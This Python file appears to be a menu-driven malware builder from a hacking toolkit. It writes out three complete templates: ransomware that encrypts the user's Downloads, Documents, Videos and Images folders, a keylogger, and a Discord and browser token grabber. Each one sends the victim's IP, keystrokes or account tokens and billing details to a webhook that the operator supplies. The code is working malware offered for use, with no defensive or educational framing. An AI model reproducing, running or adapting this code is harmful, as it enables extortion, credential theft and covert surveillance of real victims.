import os
from rgbprint import gradient_print
from datetime import datetime
menu = r"""
                __  ____       __   ______                           __            
               /  |/  / |     / /  / ____/__  ____  ___  _________ _/ /_____  _____
              / /|_/ /| | /| / /  / / __/ _ \/ __ \/ _ \/ ___/ __ `/ __/ __ \/ ___/
             / /  / / | |/ |/ /  / /_/ /  __/ / / /  __/ /  / /_/ / /_/ /_/ / /    
            /_/  /_/  |__/|__/   \____/\___/_/ /_/\___/_/   \__,_/\__/\____/_/     
"""
menu2 = """

[0] Back to main
[1] Ransomware (By ZaphkielSquad)
[2] KeyLogger (By ZaphkielSquad)
[3] Token Grabber
"""

def show_menu():
    gradient_print(menu, menu2, start_color=(0,0,0), end_color=(255,255,255))

def log_with_time(message):
    current_time = datetime.now().strftime("%H:%M:%S")
    print(f"[{current_time}] {message}")


def run():

    File2 = r"""
import os
import getpass
from cryptography.fernet import Fernet, InvalidToken
import requests

rojo = "\033[91m"
url = "https://api.ipify.org"
usuario = getpass.getuser()
ip = requests.get(url).text
webhook = "{{webhook1}}"
data = {
    "content": f"IP: {ip} \n Usuario: {usuario}"
}
requests.post(webhook, json=data)

clave = Fernet.generate_key()
obj = Fernet(clave)

directorios = [
    fr"C:/Users/{usuario}/Downloads",
    fr"C:/Users/{usuario}/Videos",
    fr"C:/Users/{usuario}/Documents",
    fr"C:/Users/{usuario}/Images"
]

for directorio in directorios:
    for archivo in os.listdir(directorio):
        ruta_completa = os.path.join(directorio, archivo)
        if os.path.isfile(ruta_completa):
            try:
                with open(ruta_completa, "rb") as file:
                    contenido = file.read()
                    contenido_encriptado = obj.encrypt(contenido)

                with open(ruta_completa, "wb") as file:
                    file.write(contenido_encriptado)
            except (PermissionError, OSError):
                pass
print(f"{rojo}Tus archivos de tu PC han sido encriptados por el ZSWare.")

contraseña = input(f"{rojo}Escribe la contraseña para recuperar tus archivos: ")

if contraseña == "{{contraseña}}":
    for directorio in directorios:
        for archivo in os.listdir(directorio):
            ruta_completa = os.path.join(directorio, archivo)
            if os.path.isfile(ruta_completa):
                try:
                    with open(ruta_completa, "rb") as file:
                        contenido = file.read()
                        contenido_desencriptado = obj.decrypt(contenido)

                    with open(ruta_completa, "wb") as file:
                        file.write(contenido_desencriptado)
                except (PermissionError, OSError):
                    pass
    print(f"{rojo}Tus archivos han sido desencriptados con éxito")"""
    try:
        gradient_print(f"File Name: ", start_color=(0,0,0), end_color=(255,255,255))
        nombre_archivo = input().strip()
        gradient_print(f"Enter Your Webhook: ", start_color=(0,0,0), end_color=(255,255,255))
        webhook1 = input().strip()
        gradient_print(f"Enter Your New Password: ", start_color=(0,0,0), end_color=(255,255,255))
        contraseña = input().strip()
        code = File2
        code = code.replace("{{webhook1}}", webhook1)
        code = code.replace("{{contraseña}}", contraseña)
        with open(f"{nombre_archivo}.py", "w", encoding="utf-8") as f:
            f.write(code)

        gradient_print(f"[+] Creado {nombre_archivo}.py", start_color=(144,238,144), end_color=(0,100,0))
    except Exception as e:
        gradient_print(f"[-] Error creating the file: {e}", start_color=(255,102,102), end_color=(139,0,0))

def key():
    File1 = r"""
from pynput.keyboard import Key, Listener
import getpass
import requests
import time
import threading

webhook = "{{webhook1}}"
usuario = getpass.getuser()

buffer = []
last_time = time.time()
inactivity_timeout = 10

def presionar_tecla(key):
    global last_time
    last_time = time.time()
    try:
        if isinstance(key, Key):
            if key == Key.space:
                buffer.append(" ")
            elif key == Key.enter:
                buffer.append("\n")
                enviar_datos()
            elif key in {Key.shift, Key.shift_r, Key.shift_l, Key.ctrl_l, Key.ctrl_r, Key.alt_l, Key.alt_r, Key.esc, Key.backspace, Key.caps_lock}:
                return
            else:
                buffer.append(f"[{str(key)}]")
        else:
            buffer.append(str(key).replace("'", ""))
    except:
        pass

def enviar_datos():
    global buffer
    if buffer:
        mensaje = "".join(buffer)
        if mensaje.strip():
            payload = {"content": f"Usuario: {usuario}\nMensaje: {mensaje}"}
            try:
                requests.post(webhook, json=payload)
            except:
                pass
        buffer.clear()

def verificar_inactividad():
    while True:
        time.sleep(inactivity_timeout)
        if time.time() - last_time >= inactivity_timeout and buffer:
            enviar_datos()

threading.Thread(target=verificar_inactividad, daemon=True).start()

def soltar_tecla(key):
    if key == Key.esc:
        return False

with Listener(on_press=presionar_tecla, on_release=soltar_tecla) as listener:
    listener.join()"""
    try:
        gradient_print(f"File Name: ", start_color=(0,0,0), end_color=(255,255,255))
        nombre_archivo = input().strip()
        gradient_print(f"Enter Your Webhook: ", start_color=(0,0,0), end_color=(255,255,255))
        webhook1 = input().strip()
        code = File1
        code = code.replace("{{webhook1}}", webhook1)
        with open(f"{nombre_archivo}.py", "w", encoding="utf-8") as f:
            f.write(code)

        gradient_print(f"[+] Creado {nombre_archivo}.py", start_color=(144,238,144), end_color=(0,100,0))
    except Exception as e:
        gradient_print(f"[-] Error creating the file: {e}", start_color=(255,102,102), end_color=(139,0,0))

def token():
    File2 = r"""import os
if os.name != "nt":
    exit()
from re import findall
from json import loads, dumps
from base64 import b64decode
from subprocess import Popen, PIPE
from urllib.request import Request, urlopen
from datetime import datetime
from threading import Thread
from time import sleep
from sys import argv
LOCAL = os.getenv("LOCALAPPDATA")
ROAMING = os.getenv("APPDATA")
PATHS = {
    "Discord"           : ROAMING + "\\\\Discord",
    "Discord Canary"    : ROAMING + "\\\\discordcanary",
    "Discord PTB"       : ROAMING + "\\\\discordptb",
    "Google Chrome"     : LOCAL + "\\\\Google\\\\Chrome\\\\User Data\\\\Default",
    "Opera"             : ROAMING + "\\\\Opera Software\\\\Opera Stable",
    "Brave"             : LOCAL + "\\\\BraveSoftware\\\\Brave-Browser\\\\User Data\\\\Default",
    "Yandex"            : LOCAL + "\\\\Yandex\\\\YandexBrowser\\\\User Data\\\\Default"
}
def getheaders(token=None, content_type="application/json"):
    headers = {
        "Content-Type": content_type,
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.11 (KHTML, like Gecko) Chrome/23.0.1271.64 Safari/537.11"
    }
    if token:
        headers.update({"Authorization": token})
    return headers
def getuserdata(token):
    try:
        return loads(urlopen(Request("https://discordapp.com/api/v6/users/@me", headers=getheaders(token))).read().decode())
    except:
        pass
def gettokens(path):
    path += "\\\\Local Storage\\\\leveldb"
    tokens = []
    for file_name in os.listdir(path):
        if not file_name.endswith(".log") and not file_name.endswith(".ldb"):
            continue
        for line in [x.strip() for x in open(f"{path}\\\\{file_name}", errors="ignore").readlines() if x.strip()]:
            for regex in (r"[\w-]{24}\.[\w-]{6}\.[\w-]{27}", r"mfa\.[\w-]{84}"):
                for token in findall(regex, line):
                    tokens.append(token)
    return tokens
def getip():
    ip = "None"
    try:
        ip = urlopen(Request("https://api.ipify.org")).read().decode().strip()
    except:
        pass
    return ip
def getavatar(uid, aid):
    url = f"https://cdn.discordapp.com/avatars/{uid}/{aid}.gif"
    try:
        urlopen(Request(url))
    except:
        url = url[:-4]
    return url
def gethwid():
    p = Popen("wmic csproduct get uuid", shell=True, stdin=PIPE, stdout=PIPE, stderr=PIPE)
    return (p.stdout.read() + p.stderr.read()).decode().split("\\n")[1]
def getchat(token, uid):
    try:
        return loads(urlopen(Request("https://discordapp.com/api/v6/users/@me/channels", headers=getheaders(token), data=dumps({"recipient_id": uid}).encode())).read().decode())["id"]
    except:
        pass
def has_payment_methods(token):
    try:
        return bool(len(loads(urlopen(Request("https://discordapp.com/api/v6/users/@me/billing/payment-sources", headers=getheaders(token))).read().decode())) > 0)
    except:
        pass
def send_message(token, chat_id, form_data):
    try:
        urlopen(Request(f"https://discordapp.com/api/v6/channels/{chat_id}/messages", headers=getheaders(token, "multipart/form-data; boundary=---------------------------325414537030329320151394843687"), data=form_data.encode())).read().decode()
    except:
        pass
def main():
    cache_path = ROAMING + "\\\\.cache~$"
    embeds = []
    working = []
    checked = []
    already_cached_tokens = []
    working_ids = []
    ip = getip()
    pc_username = os.getenv("UserName")
    pc_name = os.getenv("COMPUTERNAME")
    for platform, path in PATHS.items():
        if not os.path.exists(path):
            continue
        for token in gettokens(path):
            if token in checked:
                continue
            checked.append(token)
            uid = None
            if not token.startswith("mfa."):
                try:
                    uid = b64decode(token.split(".")[0].encode()).decode()
                except:
                    pass
                if not uid or uid in working_ids:
                    continue
            user_data = getuserdata(token)
            if not user_data:
                continue
            working_ids.append(uid)
            working.append(token)
            username = user_data["username"] + "#" + str(user_data["discriminator"])
            user_id = user_data["id"]
            avatar_id = user_data["avatar"]
            avatar_url = getavatar(user_id, avatar_id)
            email = user_data.get("email")
            phone = user_data.get("phone")
            nitro = bool(user_data.get("premium_type"))
            billing = bool(has_payment_methods(token))
            embed = {
                "color": 0x7289da,
                "fields": [
                    {
                        "name": "**Account Info**",
                        "value": f'Email: {email}\\nPhone: {phone}\\nNitro: {nitro}\\nBilling Info: {billing}',
                        "inline": True
                    },
                    {
                        "name": "**PC Info**",
                        "value": f'IP: {ip}\\nUsername: {pc_username}\\nPC Name: {pc_name}\\nToken Location: {platform}',
                        "inline": True
                    },
                    {
                        "name": "**Token**",
                        "value": token,
                        "inline": False
                    }
                ],
                "author": {
                    "name": f"{username} ({user_id})",
                    "icon_url": avatar_url
                },
                "footer": {
                
                }
            }
            embeds.append(embed)
    with open(cache_path, "a") as file:
        for token in checked:
            if not token in already_cached_tokens:
                file.write(token + "\\n")
    if len(working) == 0:
        working.append('123')
    webhook = {
        "content": "",
        "embeds": embeds,
        "username": "IZ Grabber",
        "avatar_url": "https://i.postimg.cc/3r25TB7b/46deff2fd43949068337e0ab22bb7bb1.jpg"
    }
    try:
        urlopen(Request("{{XD}}", data=dumps(webhook).encode(), headers=getheaders()))
    except:
        pass

main()"""
    try:
        gradient_print(f"File Name: ", start_color=(0,0,0), end_color=(255,255,255))
        filename = input().strip()
        gradient_print(f"Enter Your Webhook: ", start_color=(0,0,0), end_color=(255,255,255))
        webhook1 = input().strip()
        code = File2
        code = code.replace("{{XD}}", webhook1)
        desktop = os.path.join(os.path.expanduser("~"), "Desktop")
        with open(os.path.join(desktop, f"{filename}.py"), "w", encoding="utf-8") as f:
            f.write(code)
        
        gradient_print(f"[+] Created file {filename}.py", start_color=(144,238,144), end_color=(0,100,0))
    except Exception as e:
        gradient_print(f"[-] Error creating the file: {e}", start_color=(255,102,102), end_color=(139,0,0))

def main():
    while True:
        os.system('cls' if os.name == 'nt' else 'clear')
        show_menu()
        try:
            gradient_print("┌───( User@IZTool )─/Main ]", start_color=(128, 128, 128), end_color=(255, 255, 255),)
            choice = int(input("└─ $"))
            if choice == 0:
                os.system('python IZ_Tool.py')
                break
            elif choice == 1:
                run()
            elif choice == 2:
                key()
            elif choice == 3:
                token()
            else:
                log_with_time("\033[31m[!] Invalid choice \033[0m")
        except ValueError:
            log_with_time("\033[31m[!] Please enter a valid number\033[0m")
        input("\nPress Enter to return to the main menu...\033[0m")

if __name__ == "__main__":
    main()